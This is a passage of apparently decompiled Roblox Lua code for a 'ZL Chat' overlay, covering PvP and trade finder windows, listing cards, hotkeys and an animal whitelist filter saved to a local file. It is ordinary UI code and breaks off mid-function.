		v.LayoutOrder = i
	end

	local n13 = 0

	for _, child in ipairs(PlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") and child:GetAttribute("ItemId") then
			n13 = n13 + child.AbsoluteSize.Y + 8
		end
	end

	PlayersScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, math.max(n13, 50))

	local EmptyMessage = PlayersScrollingFrame:FindFirstChild("EmptyMessage")

	if EmptyMessage then
		EmptyMessage:Destroy()
	end

	if #pvpListings == 0 then
		local TextLabel = Instance.new("TextLabel")

		TextLabel.Name = "EmptyMessage"
		TextLabel.Size = UDim2.new(1, 0, 0, 40)
		TextLabel.Position = UDim2.new(0, 0, 0.5, -20)
		TextLabel.AnchorPoint = Vector2.new(0, 0.5)
		TextLabel.BackgroundTransparency = 1
		TextLabel.Text = "No hay jugadores disponibles"
		TextLabel.TextColor3 = Color3.fromRGB(230, 230, 235)
		TextLabel.TextSize = 13
		TextLabel.Font = Enum.Font.Gotham
		TextLabel.Parent = PlayersScrollingFrame
	end
end
updateTradePlayersListIncremental = function()
	if t1.isInterfacePaused then
		return
	end

	local TradePlayersScrollingFrame = t1.parent12 and t1.parent12:FindFirstChild("TradePlayersScrollingFrame", true)

	if not TradePlayersScrollingFrame then
		return
	end

	local tradeListings = t1.tradeListings or {}
	local t56 = {}

	for _, child in ipairs(TradePlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") then
			if not child.Name:match("^TradeCard_") then
				if not child.Name:match("^Card_") then
					continue
				end
			end

			local attribute = child:GetAttribute("ItemId")

			if attribute then
				t56[attribute] = child
			else
				child:Destroy()
			end
		end
	end

	for i, tradeListing in ipairs(tradeListings) do
		if i <= 24 then
			if t1.isPlayerBlocked and t1.isPlayerBlocked(tradeListing.username) then
				if t56[tradeListing.id] then
					t56[tradeListing.id]:Destroy()
					t56[tradeListing.id] = nil
				end
			else
				local v1155, UIStroke, color3

				if t1.showOwnPosts == false and tradeListing.username then
					local v1158 = string.lower(tostring(tradeListing.username))

					if v1158 and v1158 == string.lower(LocalPlayer.Name) then
						if not t56[tradeListing.id] then
							continue
						end

						t56[tradeListing.id]:Destroy()
						t56[tradeListing.id] = nil

						continue
					end

					if t56[tradeListing.id] then
						t56[tradeListing.id].LayoutOrder = i

						continue
					end

					v1155 = t1.createFrame6(tradeListing, i, true)
					v1155:SetAttribute("ItemId", tradeListing.id)
					v1155.Name = "TradeCard_" .. tradeListing.id
					v1155.LayoutOrder = i
					v1155.ZIndex = 1020
					v1155.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
					v1155.BackgroundTransparency = 0
					UIStroke = Instance.new("UIStroke")
					color3 = Color3.fromRGB(0, 210, 255)
				else
					if t56[tradeListing.id] then
						t56[tradeListing.id].LayoutOrder = i

						continue
					end

					v1155 = t1.createFrame6(tradeListing, i, true)
					v1155:SetAttribute("ItemId", tradeListing.id)
					v1155.Name = "TradeCard_" .. tradeListing.id
					v1155.LayoutOrder = i
					v1155.ZIndex = 1020
					v1155.BackgroundColor3 = Color3.fromRGB(22, 21, 18)
					v1155.BackgroundTransparency = 0
					UIStroke = Instance.new("UIStroke")
					color3 = Color3.fromRGB(0, 210, 255)
				end

				UIStroke.Color = color3
				UIStroke.Thickness = 1.2
				UIStroke.Transparency = 0.35
				UIStroke.Parent = v1155

				for _, descendant in ipairs(v1155:GetDescendants()) do
					if descendant:IsA("TextLabel") then
						descendant.TextColor3 = Color3.fromRGB(255, 255, 255)
						descendant.TextTransparency = 0
					elseif descendant:IsA("TextButton") and descendant.Name == "SendButton" then
						descendant.Text = "SEND"
						descendant.TextColor3 = Color3.fromRGB(255, 255, 255)
						descendant.BackgroundColor3 = Color3.fromRGB(0, 115, 165)
						descendant.Visible = true
						descendant.ZIndex = 1101
					end
				end

				v1155.Parent = TradePlayersScrollingFrame
			end
		end
	end

	local t57 = {}

	for _, child in ipairs(TradePlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") then
			if not child.Name:match("^TradeCard_") then
				if not child.Name:match("^Card_") then
					continue
				end
			end

			local attribute = child:GetAttribute("ItemId")

			if attribute then
				local v1165 = false

				for _, tradeListing in ipairs(tradeListings) do
					if tradeListing.id == attribute then
						v1165 = true

						break
					end
				end

				if v1165 then
					table.insert(t57, child)
				else
					child:Destroy()
				end
			else
				child:Destroy()
			end
		end
	end

	table.sort(t57, function(p187, p188)
		return (p187.LayoutOrder or 999) < (p188.LayoutOrder or 999)
	end)

	for i, v in ipairs(t57) do
		v.LayoutOrder = i
	end

	if #t57 > 24 then
		for i = 25, #t57 do
			t57[i]:Destroy()
		end
	end

	local n14 = 0

	for _, child in ipairs(TradePlayersScrollingFrame:GetChildren()) do
		if child:IsA("Frame") then
			if not child.Name:match("^TradeCard_") then
				if not child.Name:match("^Card_") then
					continue
				end
			end

			n14 = n14 + child.AbsoluteSize.Y + 8
		end
	end

	TradePlayersScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, math.max(n14, 50))

	local EmptyMessage = TradePlayersScrollingFrame:FindFirstChild("EmptyMessage")

	if EmptyMessage then
		EmptyMessage:Destroy()
	end

	if #t57 == 0 then
		local TextLabel = Instance.new("TextLabel")

		TextLabel.Name = "EmptyMessage"
		TextLabel.Size = UDim2.new(1, 0, 0, 40)
		TextLabel.Position = UDim2.new(0, 0, 0.5, -20)
		TextLabel.AnchorPoint = Vector2.new(0, 0.5)
		TextLabel.BackgroundTransparency = 1
		TextLabel.Text = "📦 No hay ofertas de trade"
		TextLabel.TextColor3 = Color3.fromRGB(230, 230, 235)
		TextLabel.TextSize = 13
		TextLabel.Font = Enum.Font.Gotham
		TextLabel.Parent = TradePlayersScrollingFrame
	end
end
openPvPFinder = function()
	if t1.isItemSelectionOpen and t1.parent13 then
		t1.parent13:Destroy()
		t1.parent13 = nil
		t1.isItemSelectionOpen = false
	end

	if t1.isMainMenuOpen then
		t1.isMainMenuOpen = false
		t1.parent16.Visible = false
	end

	if t1.isTradeFinderOpen and t1.parent12 then
		t1.parent12:Destroy()
		t1.parent12 = nil
		t1.isTradeFinderOpen = false
	end

	if isNotesWindowVisible and notesGuiInstance then
		notesGuiInstance:Destroy()
		notesGuiInstance = nil
		isNotesWindowVisible = false
	end

	if t1.isPvpFinderOpen and t1.parent11 then
		t1.parent11:Destroy()
		t1.parent11 = nil
		t1.isPvpFinderOpen = false

		return
	end

	t1.isPvpFinderOpen = true
	t1.parent11 = Instance.new("Frame")
	t1.parent11.Size = UDim2.new(0, 280, 0, 320)
	t1.parent11.Position = UDim2.new(0.5, -140, 0.5, -160)
	t1.parent11.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	t1.parent11.BackgroundTransparency = 0.15
	t1.parent11.BorderSizePixel = 0
	t1.parent11.ZIndex = 1000
	t1.parent11.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = t1.parent11

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 35)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.Text = "⚔️ pf"
	TextLabel.TextColor3 = Color3.fromRGB(255, 100, 100)
	TextLabel.TextSize = 16
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 1001
	TextLabel.Parent = t1.parent11

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel
	createSideTab(t1.parent11)
	createSideTabVIP(t1.parent11)
	createSideTabChat(t1.parent11)

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 25, 0, 25)
	TextButton.Position = UDim2.new(1, -30, 0, 5)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 1002
	TextButton.Parent = t1.parent11

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if t1.parent11 then
			t1.parent11:Destroy()
			t1.parent11 = nil
			t1.isPvpFinderOpen = false
		end
	end)

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, -10, 0, 30)
	Frame.Position = UDim2.new(0, 5, 0, 40)
	Frame.BackgroundTransparency = 1
	Frame.ZIndex = 1000
	Frame.Parent = t1.parent11

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton2.Position = UDim2.new(0, 0, 0, 0)
	TextButton2.Text = "[ Add ]"
	TextButton2.TextColor3 = Color3.fromRGB(100, 200, 100)
	TextButton2.TextSize = 12
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton2.BackgroundTransparency = 0.3
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 1000
	TextButton2.Parent = Frame

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 5)
	UICorner4.Parent = TextButton2

	local TextButton3 = Instance.new("TextButton")

	TextButton3.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton3.Position = UDim2.new(0.55, 0, 0, 0)
	TextButton3.Text = "[ Filter ]"
	TextButton3.TextColor3 = Color3.fromRGB(100, 150, 255)
	TextButton3.TextSize = 12
	TextButton3.Font = Enum.Font.GothamBold
	TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton3.BackgroundTransparency = 0.3
	TextButton3.BorderSizePixel = 0
	TextButton3.ZIndex = 1000
	TextButton3.Parent = Frame

	local UICorner5 = Instance.new("UICorner")

	UICorner5.CornerRadius = UDim.new(0, 5)
	UICorner5.Parent = TextButton3

	local function v1186(p189)
		p189.MouseEnter:Connect(function()
			TweenService:Create(p189, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.1
			}):Play()
		end)
		p189.MouseLeave:Connect(function()
			TweenService:Create(p189, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.3
			}):Play()
		end)
	end

	v1186(TextButton2)
	v1186(TextButton3)

	local TextButton4 = Instance.new("TextButton")

	TextButton4.Size = UDim2.new(0.9, 0, 0, 32)
	TextButton4.Position = UDim2.new(0.05, 0, 1, -38)
	TextButton4.Text = "🎮 AUTO PVP MATCHMAKING"
	TextButton4.TextColor3 = Color3.fromRGB(0, 225, 255)
	TextButton4.TextSize = 11
	TextButton4.Font = Enum.Font.GothamBold
	TextButton4.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton4.BackgroundTransparency = 0
	TextButton4.BorderSizePixel = 0
	TextButton4.ZIndex = 9999999
	TextButton4.Parent = t1.parent11

	local UICorner6 = Instance.new("UICorner")

	UICorner6.CornerRadius = UDim.new(0, 6)
	UICorner6.Parent = TextButton4
	t1.matchmakingButton = TextButton4
	TextButton4.MouseButton1Click:Connect(function()
		if t1.isMatchmakingActive then
			t1.leaveMatchmaking()
		else
			showAnimalSelectionForMatchmaking()
		end
	end)
	TextButton4.MouseEnter:Connect(function()
		TweenService:Create(TextButton4, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.1
		}):Play()
	end)
	TextButton4.MouseLeave:Connect(function()
		TweenService:Create(TextButton4, TweenInfo.new(0.2), {
			BackgroundTransparency = 0.3
		}):Play()
	end)
	t1.updateMatchmakingButton()

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Name = "PlayersScrollingFrame"
	ScrollingFrame.Size = UDim2.new(1, -10, 1, -80)
	ScrollingFrame.Position = UDim2.new(0, 5, 0, 75)
	ScrollingFrame.BackgroundTransparency = 1
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 3
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	ScrollingFrame.ZIndex = 1000
	ScrollingFrame.Parent = t1.parent11

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Name = "MainLayout"
	UIListLayout.Padding = UDim.new(0, 8)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.Name = "FramePadding"
	UIPadding.PaddingTop = UDim.new(0, 5)
	UIPadding.PaddingLeft = UDim.new(0, 2)
	UIPadding.PaddingRight = UDim.new(0, 2)
	UIPadding.Parent = ScrollingFrame
	TextButton2.MouseButton1Click:Connect(function()
		if t1.parent11 then
			t1.parent11:Destroy()
			t1.parent11 = nil
			t1.isPvpFinderOpen = false
		end

		t1.showPlotInventoryWindow(false)
	end)
	TextButton3.MouseButton1Click:Connect(function()
		openFilterWindow()
	end)
	updatePlayersListIncremental()

	local u1192 = false
	local Position
	local Position2

	TextLabel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u1192 = true
			Position = input.Position
			Position2 = t1.parent11.Position

			local connection = UserInputService.InputChanged:Connect(function(input2)
				if u1192 then
					if input2.UserInputType == Enum.UserInputType.MouseMovement then
						local v1196 = input2.Position - Position

						t1.parent11.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1196.X, Position2.Y.Scale, Position2.Y.Offset + v1196.Y)
					end
				end
			end)
			local connection2

			connection2 = UserInputService.InputEnded:Connect(function(input2)
				if input2.UserInputType == Enum.UserInputType.MouseButton1 then
					u1192 = false
					connection:Disconnect()
					connection2:Disconnect()
				end
			end)
		end
	end)

	local connection

	connection = RunService.Heartbeat:Connect(function()
		if not t1.parent11 or not t1.parent11.Parent then
			if connection then
				connection:Disconnect()
			end

			return
		end

		if (not t1.isWebSocketSupported or #t1.pvpListings == 0) and tick() % 10 < 0.1 then
			updatePlayersListIncremental()
		end
	end)
	t1.parent11.Destroying:Connect(function()
		t1.isPvpFinderOpen = false
		t1.parent11 = nil

		if connection then
			connection:Disconnect()
		end
	end)
end
openTradeFinder = function()
	if t1.isItemSelectionOpen and t1.parent13 then
		t1.parent13:Destroy()
		t1.parent13 = nil
		t1.isItemSelectionOpen = false
	end

	if t1.isMainMenuOpen then
		t1.isMainMenuOpen = false
		t1.parent16.Visible = false
	end

	if isNotesWindowVisible and notesGuiInstance then
		notesGuiInstance:Destroy()
		notesGuiInstance = nil
		isNotesWindowVisible = false
	end

	if t1.isPvpFinderOpen and t1.parent11 then
		t1.parent11:Destroy()
		t1.parent11 = nil
		t1.isPvpFinderOpen = false
	end

	if t1.isTradeFinderOpen and t1.parent12 then
		t1.parent12:Destroy()
		t1.parent12 = nil
		t1.isTradeFinderOpen = false

		return
	end

	t1.isTradeFinderOpen = true
	t1.parent12 = Instance.new("Frame")
	t1.parent12.Size = UDim2.new(0, 280, 0, 320)
	t1.parent12.Position = UDim2.new(0.5, -140, 0.5, -160)
	t1.parent12.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	t1.parent12.BackgroundTransparency = 0.15
	t1.parent12.BorderSizePixel = 0
	t1.parent12.ZIndex = 1000
	t1.parent12.Parent = t1.zlChat

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = t1.parent12

	local TextLabel = Instance.new("TextLabel")

	TextLabel.Size = UDim2.new(1, 0, 0, 35)
	TextLabel.Position = UDim2.new(0, 0, 0, 0)
	TextLabel.Text = "📦 tf"
	TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextLabel.TextSize = 16
	TextLabel.Font = Enum.Font.GothamBold
	TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	TextLabel.BackgroundTransparency = 0.1
	TextLabel.BorderSizePixel = 0
	TextLabel.ZIndex = 1001
	TextLabel.Parent = t1.parent12

	local UICorner2 = Instance.new("UICorner")

	UICorner2.CornerRadius = UDim.new(0, 10)
	UICorner2.Parent = TextLabel
	createSideTab(t1.parent12)
	createSideTabVIP(t1.parent12)
	createSideTabChat(t1.parent12)

	local TextButton = Instance.new("TextButton")

	TextButton.Size = UDim2.new(0, 25, 0, 25)
	TextButton.Position = UDim2.new(1, -30, 0, 5)
	TextButton.Text = "X"
	TextButton.TextColor3 = Color3.new(1, 1, 1)
	TextButton.TextSize = 12
	TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
	TextButton.BorderSizePixel = 0
	TextButton.ZIndex = 1002
	TextButton.Parent = t1.parent12

	local UICorner3 = Instance.new("UICorner")

	UICorner3.CornerRadius = UDim.new(0, 5)
	UICorner3.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		if t1.parent12 then
			t1.parent12:Destroy()
			t1.parent12 = nil
			t1.isTradeFinderOpen = false
		end
	end)

	local Frame = Instance.new("Frame")

	Frame.Size = UDim2.new(1, -10, 0, 30)
	Frame.Position = UDim2.new(0, 5, 0, 40)
	Frame.BackgroundTransparency = 1
	Frame.ZIndex = 1000
	Frame.Parent = t1.parent12

	local TextButton2 = Instance.new("TextButton")

	TextButton2.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton2.Position = UDim2.new(0, 0, 0, 0)
	TextButton2.Text = "[ Offer ]"
	TextButton2.TextColor3 = Color3.fromRGB(100, 200, 255)
	TextButton2.TextSize = 12
	TextButton2.Font = Enum.Font.GothamBold
	TextButton2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton2.BackgroundTransparency = 0.3
	TextButton2.BorderSizePixel = 0
	TextButton2.ZIndex = 1000
	TextButton2.Parent = Frame

	local UICorner4 = Instance.new("UICorner")

	UICorner4.CornerRadius = UDim.new(0, 5)
	UICorner4.Parent = TextButton2

	local TextButton3 = Instance.new("TextButton")

	TextButton3.Size = UDim2.new(0.45, -5, 1, 0)
	TextButton3.Position = UDim2.new(0.55, 0, 0, 0)
	TextButton3.Text = "[ Filter ]"
	TextButton3.TextColor3 = Color3.fromRGB(100, 150, 255)
	TextButton3.TextSize = 12
	TextButton3.Font = Enum.Font.GothamBold
	TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
	TextButton3.BackgroundTransparency = 0.3
	TextButton3.BorderSizePixel = 0
	TextButton3.ZIndex = 1000
	TextButton3.Parent = Frame

	local UICorner5 = Instance.new("UICorner")

	UICorner5.CornerRadius = UDim.new(0, 5)
	UICorner5.Parent = TextButton3

	local function v1209(p190)
		p190.MouseEnter:Connect(function()
			TweenService:Create(p190, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.1
			}):Play()
		end)
		p190.MouseLeave:Connect(function()
			TweenService:Create(p190, TweenInfo.new(0.2), {
				BackgroundTransparency = 0.3
			}):Play()
		end)
	end

	v1209(TextButton2)
	v1209(TextButton3)

	local ScrollingFrame = Instance.new("ScrollingFrame")

	ScrollingFrame.Name = "TradePlayersScrollingFrame"
	ScrollingFrame.Size = UDim2.new(1, -10, 1, -80)
	ScrollingFrame.Position = UDim2.new(0, 5, 0, 75)
	ScrollingFrame.BackgroundTransparency = 1
	ScrollingFrame.BorderSizePixel = 0
	ScrollingFrame.ScrollBarThickness = 3
	ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
	ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
	ScrollingFrame.ZIndex = 1000
	ScrollingFrame.Parent = t1.parent12

	local UIListLayout = Instance.new("UIListLayout")

	UIListLayout.Name = "MainLayout"
	UIListLayout.Padding = UDim.new(0, 8)
	UIListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Center
	UIListLayout.VerticalAlignment = Enum.VerticalAlignment.Top
	UIListLayout.SortOrder = Enum.SortOrder.LayoutOrder
	UIListLayout.Parent = ScrollingFrame

	local UIPadding = Instance.new("UIPadding")

	UIPadding.Name = "FramePadding"
	UIPadding.PaddingTop = UDim.new(0, 5)
	UIPadding.PaddingLeft = UDim.new(0, 2)
	UIPadding.PaddingRight = UDim.new(0, 2)
	UIPadding.Parent = ScrollingFrame
	TextButton2.MouseButton1Click:Connect(function()
		if t1.parent12 then
			t1.parent12:Destroy()
			t1.parent12 = nil
			t1.isTradeFinderOpen = false
		end

		t1.showPlotInventoryWindow(true)
	end)
	TextButton3.MouseButton1Click:Connect(function()
		openFilterWindow()
	end)
	updateTradePlayersListIncremental()

	local u1213 = false
	local Position
	local Position2

	TextLabel.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.MouseButton1 then
			u1213 = true
			Position = input.Position
			Position2 = t1.parent12.Position

			local connection = UserInputService.InputChanged:Connect(function(input2)
				if u1213 and input2.UserInputType == Enum.UserInputType.MouseMovement then
					local v1217 = input2.Position - Position

					t1.parent12.Position = UDim2.new(Position2.X.Scale, Position2.X.Offset + v1217.X, Position2.Y.Scale, Position2.Y.Offset + v1217.Y)
				end
			end)
			local connection2

			connection2 = UserInputService.InputEnded:Connect(function(input2)
				if input2.UserInputType == Enum.UserInputType.MouseButton1 then
					u1213 = false
					connection:Disconnect()
					connection2:Disconnect()
				end
			end)
		end
	end)

	local connection

	connection = RunService.Heartbeat:Connect(function()
		if t1.parent12 and t1.parent12.Parent then
			if (not t1.isWebSocketSupported or #t1.tradeListings == 0) and tick() % 10 < 0.1 then
				updateTradePlayersListIncremental()
			end

			return
		end

		if connection then
			connection:Disconnect()
		end
	end)
	t1.parent12.Destroying:Connect(function()
		t1.isTradeFinderOpen = false
		t1.parent12 = nil

		if connection then
			connection:Disconnect()
		end
	end)
end
t1.pvPFinderButton.MouseButton1Click:Connect(openPvPFinder)
t1.tradeFinderButton.MouseButton1Click:Connect(openTradeFinder)
t1.sendButton.MouseButton1Click:Connect(function()
	sendMessage(t1.textBox.Text)
end)
t1.textBox.FocusLost:Connect(function(enterPressed)
	if enterPressed then
		sendMessage(t1.textBox.Text)
	end
end)
task.spawn(function()
	while true do
		if t1.isMainMenuOpen then
			fetchMessages()
			task.wait(0.8)
		else
			task.wait(5)
		end
	end
end)
UserInputService.InputBegan:Connect(function(input, gameProcessed)
	if gameProcessed then
		return
	end

	if input.KeyCode == Enum.KeyCode.F8 then
		toggleChat()
	elseif input.KeyCode == Enum.KeyCode.F9 then
		openPvPFinder()
	elseif input.KeyCode == Enum.KeyCode.F10 then
		openTradeFinder()
	elseif input.KeyCode == Enum.KeyCode.Slash and t1.isMainMenuOpen then
		input:CaptureFocus()
	end
end)
filterData = {
	whitelist = {},
	enabled = false,
	searchText = ""
}
t1.saveFilterWhitelist = function()
	pcall(function()
		if writefile then
			local json = HttpService:JSONEncode(filterData.whitelist)

			writefile("ZLChat_Filter_Whitelist.txt", json)

			return
		end
	end)
end
t1.loadFilterWhitelist = function()
	if not pcall(function()
		if not readfile then
			return
		end

		if isfile("ZLChat_Filter_Whitelist.txt") then
			local txt = readfile("ZLChat_Filter_Whitelist.txt")
			local data = HttpService:JSONDecode(txt)

			if type(data) == "table" then
				filterData.whitelist = data
			end
		end
	end) then
		filterData.whitelist = {}
	end
end
t1.loadFilterWhitelist()
isAnimalInWhitelist = function(p191)
	if not filterData.enabled then
		return true
	end

	if #filterData.whitelist == 0 then
		return true
	end

	local v1223 = string.lower(p191 or "")

	for _, v in ipairs(filterData.whitelist) do
		local v1226 = string.lower(v)

		if v1223 == v1226 or string.find(v1223, v1226) or string.find(v1226, v1223) then
			return true
		end
	end

	return false
end

do
	t1.findAnimalSearchMatches = function(p192)
		if not p192 or #p192 < 3 then
			return {}
		end

		local v1227 = string.lower(p192)
		local t58 = {}
		local v1229 = getAllAnimalNames()

		if #v1229 == 0 then
			print("⚠️ No se encontraron nombres en Brainrot...")

			if t1.BrainrotSizes then
				t1.BrainrotSizes:IsA("Folder")
			end

			return t58
		end

		for _, v in ipairs(v1229) do
			local v1232 = string.lower(v)

			if string.find(v1232, v1227, 1, true) then
				local v1233 = t1.BrainrotAssets.getModel(v)

				if v1233 then
					table.insert(t58, {
						name = v,
						model = v1233,
						matchScore = #v1227 / #v1232
					})
				end
			end
		end

		table.sort(t58, function(p193, p194)
			return p193.matchScore > p194.matchScore
		end)

		return t58
	end
end

do
	openFilterWindow = function()
		if t1.isMainMenuOpen then
			t1.isMainMenuOpen = false
			t1.parent16.Visible = false
		end

		if t1.isPvpFinderOpen and t1.parent11 then
			t1.parent11:Destroy()
			t1.parent11 = nil
			t1.isPvpFinderOpen = false
		end

		if t1.isTradeFinderOpen and t1.parent12 then
			t1.parent12:Destroy()
			t1.parent12 = nil
			t1.isTradeFinderOpen = false
		end

		if t1.isItemSelectionOpen and t1.parent13 then
			t1.parent13:Destroy()
			t1.parent13 = nil
			t1.isItemSelectionOpen = false

			return
		end

		t1.isItemSelectionOpen = true
		t1.parent13 = Instance.new("Frame")
		t1.parent13.Size = UDim2.new(0, 280, 0, 320)
		t1.parent13.Position = UDim2.new(0.5, -140, 0.5, -160)
		t1.parent13.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
		t1.parent13.BackgroundTransparency = 0.15
		t1.parent13.BorderSizePixel = 0
		t1.parent13.ZIndex = 100
		t1.parent13.Parent = t1.zlChat

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 10)
		UICorner.Parent = t1.parent13

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(1, 0, 0, 35)
		TextLabel.Position = UDim2.new(0, 0, 0, 0)
		TextLabel.Text = "🐾 Whitelist Manager"
		TextLabel.TextColor3 = Color3.fromRGB(100, 200, 255)
		TextLabel.TextSize = 16
		TextLabel.Font = Enum.Font.GothamBold
		TextLabel.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
		TextLabel.BackgroundTransparency = 0.1
		TextLabel.BorderSizePixel = 0
		TextLabel.ZIndex = 1001
		TextLabel.Parent = t1.parent13

		local UICorner2 = Instance.new("UICorner")

		UICorner2.CornerRadius = UDim.new(0, 10)
		UICorner2.Parent = TextLabel

		local TextButton = Instance.new("TextButton")

		TextButton.Size = UDim2.new(0, 25, 0, 25)
		TextButton.Position = UDim2.new(1, -30, 0, 5)
		TextButton.Text = "X"
		TextButton.TextColor3 = Color3.new(1, 1, 1)
		TextButton.TextSize = 12
		TextButton.BackgroundColor3 = Color3.fromRGB(220, 53, 69)
		TextButton.BorderSizePixel = 0
		TextButton.ZIndex = 1002
		TextButton.Parent = t1.parent13

		local UICorner3 = Instance.new("UICorner")

		UICorner3.CornerRadius = UDim.new(0, 5)
		UICorner3.Parent = TextButton
		TextButton.MouseButton1Click:Connect(function()
			if t1.parent13 then
				t1.parent13:Destroy()
				t1.parent13 = nil
				t1.isItemSelectionOpen = false
			end
		end)

		local Frame = Instance.new("Frame")

		Frame.Size = UDim2.new(1, -10, 0, 30)
		Frame.Position = UDim2.new(0, 5, 0, 40)
		Frame.BackgroundTransparency = 1
		Frame.ZIndex = 5000
		Frame.Parent = t1.parent13

		local TextButton2 = Instance.new("TextButton")

		TextButton2.Size = UDim2.new(0.45, -5, 1, 0)
		TextButton2.Position = UDim2.new(0, 0, 0, 0)
		TextButton2.Text = filterData.enabled and "✓ Filter ON" or "✗ Filter OFF"
		TextButton2.TextColor3 = filterData.enabled and Color3.fromRGB(40, 167, 69) or Color3.fromRGB(220, 53, 69)
		TextButton2.TextSize = 11
		TextButton2.Font = Enum.Font.GothamBold
		TextButton2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		TextButton2.BackgroundTransparency = 0.3
		TextButton2.BorderSizePixel = 0
		TextButton2.ZIndex = 1000
		TextButton2.Parent = Frame

		local UICorner4 = Instance.new("UICorner")

		UICorner4.CornerRadius = UDim.new(0, 5)
		UICorner4.Parent = TextButton2

		local TextButton3 = Instance.new("TextButton")

		TextButton3.Size = UDim2.new(0.45, -5, 1, 0)
		TextButton3.Position = UDim2.new(0.55, 0, 0, 0)
		TextButton3.Text = "[ Limpiar ]"
		TextButton3.TextColor3 = Color3.fromRGB(255, 100, 100)
		TextButton3.TextSize = 11
		TextButton3.Font = Enum.Font.GothamBold
		TextButton3.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		TextButton3.BackgroundTransparency = 0.3
		TextButton3.BorderSizePixel = 0
		TextButton3.ZIndex = 1000
		TextButton3.Parent = Frame

		local UICorner5 = Instance.new("UICorner")

		UICorner5.CornerRadius = UDim.new(0, 5)
		UICorner5.Parent = TextButton3

		local function v1244(p195)
			p195.MouseEnter:Connect(function()
				TweenService:Create(p195, TweenInfo.new(0.2), {
					BackgroundTransparency = 0.1
				}):Play()
			end)
			p195.MouseLeave:Connect(function()
				TweenService:Create(p195, TweenInfo.new(0.2), {
					BackgroundTransparency = 0.3
				}):Play()
			end)
		end

		v1244(TextButton2)
		v1244(TextButton3)

		local TextBox = Instance.new("TextBox")

		TextBox.Size = UDim2.new(1, -10, 0, 35)
		TextBox.Position = UDim2.new(0, 5, 0, 75)
		TextBox.PlaceholderText = "🔍 Search animal (min 3 letters)..."
		TextBox.Text = ""
		TextBox.TextSize = 12
		TextBox.TextColor3 = Color3.new(1, 1, 1)
		TextBox.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
		TextBox.BackgroundTransparency = 0.3
		TextBox.BorderSizePixel = 0
		TextBox.ClearTextOnFocus = false
		TextBox.ZIndex = 1000
		TextBox.Parent = t1.parent13

		local UICorner6 = Instance.new("UICorner")

		UICorner6.CornerRadius = UDim.new(0, 6)
		UICorner6.Parent = TextBox

		local ScrollingFrame = Instance.new("ScrollingFrame")

